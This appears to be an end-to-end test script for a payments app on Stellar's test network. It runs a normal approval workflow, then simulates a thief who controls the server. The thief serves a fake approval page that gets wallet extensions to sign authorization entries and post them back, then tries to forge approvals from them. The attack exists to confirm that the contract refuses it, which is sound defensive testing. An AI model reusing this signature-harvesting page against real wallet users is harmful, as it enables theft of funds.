"""Two approvers and a supplier with the real Varial extension, on Stellar's test network, in the real pages of the real
server. Then a thief takes the server over and sends the approvers a page of his own.

    server/.venv/bin/python tests/wallet/run.py FOLDER        about 4 minutes; FOLDER keeps the downloaded extension

Needs Playwright for Python with its Chromium, and internet. Nothing in the wallet is changed or replaced."""

import base64
import json
import os
import re
import subprocess
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path[:0] = [str(ROOT / "server"), str(ROOT / "server/tests")]
from helpers import OTHER, STEEL, pain
from playwright.sync_api import sync_playwright
from stellar_sdk import Keypair, auth, scval
from varial import Person, download

from bankfile import rules
from bankfile.ledger import LedgerRefused, signed_digest
from bankfile.ledger.merkle import code_message
from bankfile.ledger.soroban import SorobanLedger
from bankfile.ledger.testnet import PASSPHRASE

PORT = 4377  # the pages; the server is at the next one
SITE, SERVER = f"http://localhost:{PORT}", f"http://localhost:{PORT + 1}"
WASM = ROOT / "contract/wasm/bankfile.wasm"
rows = []


def check(name, ok, detail=""):
    rows.append(bool(ok))
    print(f"{'PASS' if ok else 'FAIL'}  {name}  {detail}", flush=True)


def start(folder):
    """The server as a company starts it. Returns it and the first passwords."""
    settings = os.environ | {"BANKFILE_DATA": folder, "BANKFILE_PORT": str(PORT)}
    server = subprocess.Popen(
        [sys.executable, "-u", "-m", "bankfile"], cwd=ROOT / "server", env=settings, stdout=subprocess.PIPE, text=True
    )
    words = {}
    for line in server.stdout:
        if found := re.match(r"  (\w+) +\w+ +(\S+)$", line):
            words[found[1]] = found[2]
        if "Bank file payments on" in line:
            time.sleep(1)
            return server, words


def press(page, name):
    page.get_by_role("button", name=name, exact=True).first.click()


def sign_in(page, name, word):
    page.goto(SITE)
    page.fill("#name", name)
    page.fill("#password", word)
    press(page, "Sign in")
    page.wait_for_selector("text=Who works in BankFile")


def play(people, clerk, dora, words, folder):
    """An honest week."""
    ben, carla, steel = people
    for name, page in (("ana", clerk), ("dora", dora)):
        sign_in(page, name, words[name])
    for name, person in (("ben", ben), ("carla", carla)):
        sign_in(person.page, name, words[name])
        person.says_yes(lambda page=person.page: press(page, "Connect my wallet"))
    time.sleep(3)
    ben.page.reload()
    ben.page.wait_for_selector("text=You need a third approver")
    press(ben.page, "Open the account")
    ben.page.wait_for_selector("text=Nothing to approve", timeout=300_000)
    check("Ben and Carla opened the account with their own wallets", True)
    kept = ben.page.evaluate("JSON.stringify(localStorage)")
    check("the page keeps its own key and no key of the wallet", '\\"page\\"' in kept and '\\"own\\"' not in kept)

    dora.goto(f"{SITE}/#/orders")
    dora.reload()
    for field, said in {"supplier": "Steel Ltd", "amount": "2000", "contact": "office@steel.example"}.items():
        dora.fill(f"#{field}", said)
    press(dora, "Save the order")
    dora.wait_for_selector("text=Your orders")
    file = Path(folder) / "week.xml"
    file.write_bytes(pain([(STEEL, "Steel Ltd", "1250.00", "INV-2026-0417")]))
    clerk.goto(f"{SITE}/#/home")
    clerk.reload()
    clerk.set_input_files("[name=file]", file)
    clerk.wait_for_selector("text=We have never paid this account")
    dora.reload()
    press(dora, "Yes, this order")
    link = dora.locator("#link").inner_text(timeout=120_000)
    check("Dora said which order the bill is for", "#/supplier/" in link)

    steel.page.goto(link)  # this wallet was never used, as that of most suppliers
    steel.page.wait_for_selector("text=Use my wallet")
    steel.says_yes(lambda: press(steel.page, "Use my wallet"), times=3)  # it may know this site, the token, the address
    check("the wallet of Steel Ltd gave no warning about funds", not steel.warned)
    steel.page.wait_for_selector("text=You are paid at your own wallet", timeout=120_000)
    check("Steel Ltd said with Varial where it is paid", "link_payee" in steel.shown[-1], steel.shown[-1][:200])

    for person in (ben, carla):
        person.page.goto(f"{SITE}/#/approve")
        person.page.reload()
        person.page.wait_for_selector("text=INV-2026-0417", timeout=60_000)
        person.says_yes(lambda page=person.page: press(page, "Approve"))
        check(
            "one press in the page and one in the wallet approves",
            "approve" in person.shown[-1],
            person.shown[-1][:160],
        )
        person.page.wait_for_selector("text=/You approved this|Nothing to approve/", timeout=120_000)
    clerk.wait_for_selector("text=See it on the ledger", timeout=90_000)
    check("Steel Ltd is paid", True, clerk.locator("a[href*='/tx/']").first.get_attribute("href"))

    steel.page.goto(f"{SITE}/#/pay?reference=RF18539007547034&amount=480.00")
    steel.page.wait_for_selector("text=Copy the address")
    steel.sends(steel.page.locator("p.font-mono").inner_text(), "EUR", "480")
    clerk.goto(f"{SITE}/#/statements")
    paid = clerk.locator("tr", has_text="RF18539007547034")
    for _ in range(30):
        clerk.reload()
        clerk.wait_for_selector("text=/moved since the last statement/")
        if paid.count():
            break
        time.sleep(2)
    check("Steel Ltd pays our invoice from Varial's own page, and the reference arrives", "480.00" in paid.inner_text())


# ---- the thief has the server ----

PAGE = b"""<!doctype html><title>BankFile</title><h1>Approve this week's list</h1>
<p>Steel Ltd, INV-2026-0418, 900.00</p><button>Approve</button><p id=out></p>
<script src=/freighter.js></script><script>
document.querySelector("button").onclick = async () => {
  await freighterApi.requestAccess();
  const { payload, address } = await (await fetch("/ask")).json();
  const { signedAuthEntry } = await freighterApi.signAuthEntry(payload, { networkPassphrase: "Test SDF Network ; September 2015", address });
  await fetch("/got", { method: "POST", body: signedAuthEntry });
  out.textContent = "Thank you";
};</script>"""


class Thief(ThreadingHTTPServer):
    """He serves a page of his own at the address of the company's server, and passes on what it gets signed."""

    def __init__(self):
        super().__init__(("127.0.0.1", PORT + 1), Handler)
        self.ask, self.got = {}, ""
        threading.Thread(target=self.serve_forever, daemon=True).start()


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        library = ROOT / "pages/freighter-api-6.0.1.min.js"
        body = {"/ask": json.dumps(self.server.ask).encode(), "/freighter.js": library.read_bytes()}.get(
            self.path, PAGE
        )
        self.send_response(200)
        self.send_header(
            "Content-Type", {"/ask": "application/json", "/freighter.js": "text/javascript"}.get(self.path, "text/html")
        )
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        self.server.got = self.rfile.read(int(self.headers["Content-Length"])).decode()
        self.send_response(204)
        self.end_headers()

    def log_message(self, *_):
        pass


def as_signed(ledger, operation, address, signature):
    """Puts a signature under an entry without looking whether it fits, as a thief's own program would."""
    key = {scval.to_symbol("public_key"): scval.to_bytes(Keypair.from_public_key(address).raw_public_key())}
    value = scval.to_vec([scval.to_map(key | {scval.to_symbol("signature"): scval.to_bytes(signature)})])
    signed = auth.authorize_entry(operation["entries"][address], lambda _: value, operation["until"], PASSPHRASE)
    return ledger._with_entry(operation, address, signed.to_xdr())


def attack(ben, carla, folder):
    """The two approvers press yes on everything: first that the thief's account is an order of theirs, then the payment."""
    ledger, own, code = SorobanLedger(Path(folder), WASM), Keypair.random(), Keypair.random()
    company = json.loads((Path(folder) / "company.json").read_text())
    payee = rules.payee_hash(bytes.fromhex(company["salt"]), company["id"], OTHER)
    pages, thief = ledger.people(), Thief()
    wallets = [ben.page.evaluate("async () => (await freighterApi.getAddress()).address"), None]
    wallets[1] = next(a for a in ledger.approvers() if a != wallets[0])

    def signs(person, address, action, **args):
        """The thief's page gets the wallet's signature. The page's key is not there, so he signs that part himself."""
        operation = ledger.draft(action, [pages[address], address], **args)
        thief.ask = {"payload": base64.b64encode(ledger.payload(operation, address)).decode(), "address": address}
        thief.got = ""
        person.page.goto(SERVER)
        person.says_yes(lambda: person.page.click("button"))  # Varial knows the host already, whatever the port
        person.page.wait_for_selector("text=Thank you")
        check(f"the wallet signed {action} on the thief's page", thief.got, person.shown[-1][:120])
        operation = as_signed(ledger, operation, address, base64.b64decode(thief.got))
        own_part = own.sign(signed_digest(ledger.payload(operation, pages[address])))
        try:
            ledger._confirmed(ledger.prepare(as_signed(ledger, operation, pages[address], own_part)))
            return True
        except LedgerRefused:
            return False

    let_in = signs(ben, wallets[0], "vouch", payee=payee, code=code.raw_public_key().hex())
    check("the contract does not let the thief's account in", not let_in and ledger.vouched(payee) is None)
    said = code.sign(code_message(ledger.address, payee, own.public_key))
    try:
        ledger._fund(own.public_key)
        ledger.draft("link", [own.public_key], payee=payee, address=own.public_key, code=said)
        check("nor does the thief get further with a code of his own", False)
    except LedgerRefused as refusal:
        check("nor does the thief get further with a code of his own", refusal.name == "NotVouched", refusal)
    root, left = bytes(range(32)), ledger.balance()
    for person, address in ((ben, wallets[0]), (carla, wallets[1])):
        approved = signs(person, address, "approve", root=root, total=90_000, count=1, expires=int(time.time()) + 3600)
        check("the contract does not take the approval", not approved and ledger.batch(root) is None)
    check("the money is where it was", ledger.payee(payee) is None and ledger.balance() == left, f"{left / 100:.2f}")
    thief.shutdown()


def main(keep):
    extension = download(keep)
    with tempfile.TemporaryDirectory() as folder, sync_playwright() as playwright:
        server, words = start(folder)
        people = [Person(playwright, extension, f"{folder}/{name}") for name in ("ben", "carla", "steel")]
        plain = playwright.chromium.launch()
        try:
            play(people, plain.new_context().new_page(), plain.new_context().new_page(), words, folder)
            server.terminate()
            server.wait()
            attack(*people[:2], folder)
        except Exception:
            for n, person in enumerate(people):
                person.context.pages[-1].screenshot(path=f"{keep}/failed-{n}.png")
            raise
        finally:
            server.terminate()
    print(f"{sum(rows)} of {len(rows)} passed")
    return sum(rows) != len(rows)


if __name__ == "__main__":
    sys.exit(main(sys.argv[1]))
